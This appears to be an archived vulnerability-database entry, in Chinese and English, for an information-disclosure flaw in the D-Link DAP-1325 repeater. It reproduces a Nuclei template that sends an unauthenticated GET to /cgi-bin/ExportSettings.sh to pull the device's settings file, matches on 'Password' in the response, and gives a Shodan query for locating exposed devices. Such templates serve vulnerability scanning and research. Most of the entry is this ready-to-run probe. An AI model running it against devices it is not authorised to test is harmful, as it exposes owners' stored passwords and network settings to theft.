---
title: 'dlink-config-dump: D-Link DAP-1325 - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link DAP-1325
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-config-dump.yaml
biupoc_url: https://poc.biu.life/ti/JNe35LZShVBClLlvqjPK5If0f34h5dHvFR-vkGsYlC5PPcZCKvYlxcQb60Sc1pocr2nqVlg6uMl75NlGkPxRnOdoydrl62wSj1pWu_5d6AoCbA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-config-dump.yaml
- https://www.exploit-db.com/exploits/51556
- https://nvd.nist.gov/vuln/detail/CVE-2023-41186
- https://github.com/advisories/GHSA-326p-rwp7-v23g
- https://supportannouncement.us.dlink.com/announcement/publication.aspx?name=sap10351
- https://www.zerodayinitiative.com/advisories/ZDI-23-1323/
---

# dlink-config-dump: D-Link DAP-1325 - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JNe35LZShVBClLlvqjPK5If0f34h5dHvFR-vkGsYlC5PPcZCKvYlxcQb60Sc1pocr2nqVlg6uMl75NlGkPxRnOdoydrl62wSj1pWu_5d6AoCbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link DAP-1325
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Security vulnerability known as Unauthenticated access to settings or Unauthenticated configuration download. This vulnerability occurs when a device, such as a repeater, allows the download of user settings without requiring proper authentication.

## PoC

```yaml
id: dlink-config-dump

info:
  name: D-Link DAP-1325 - Information Disclosure
  author: gy741
  severity: critical
  description: |
    Security vulnerability known as Unauthenticated access to settings or Unauthenticated configuration download. This vulnerability occurs when a device, such as a repeater, allows the download of user settings without requiring proper authentication.
  reference:
    - https://www.exploit-db.com/exploits/51556
    - https://www.dropbox.com/s/eqz0ntlzqp5472l/DAP-1325.mp4?dl=0
  metadata:
    max-request: 1
    shodan-query: title:"D-LINK"
  tags: misconfig,config,dump,dlink,auth-bypass,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/ExportSettings.sh"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Password"
        case-insensitive: true

      - type: regex
        part: header
        regex:
          - 'filename="(.*)_Settings.dat'
          - 'application/octet-stream'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210081d39bcc111624a53fa0286eb6d5a0e364216afa84f9ab7ca9d3c5fffea60b98022100b0f1c2852f9c62dcd55c503f95293ea50d3ad03ec80e5b3153d49a1e98bda26b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-config-dump-d-link-dap-1325-information-disclosure.yaml`](../../pocs/2025/2025_dlink-config-dump-d-link-dap-1325-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/dlink-config-dump.yaml
- https://www.exploit-db.com/exploits/51556
- https://nvd.nist.gov/vuln/detail/CVE-2023-41186
- https://github.com/advisories/GHSA-326p-rwp7-v23g
- https://supportannouncement.us.dlink.com/announcement/publication.aspx?name=sap10351
- https://www.zerodayinitiative.com/advisories/ZDI-23-1323/
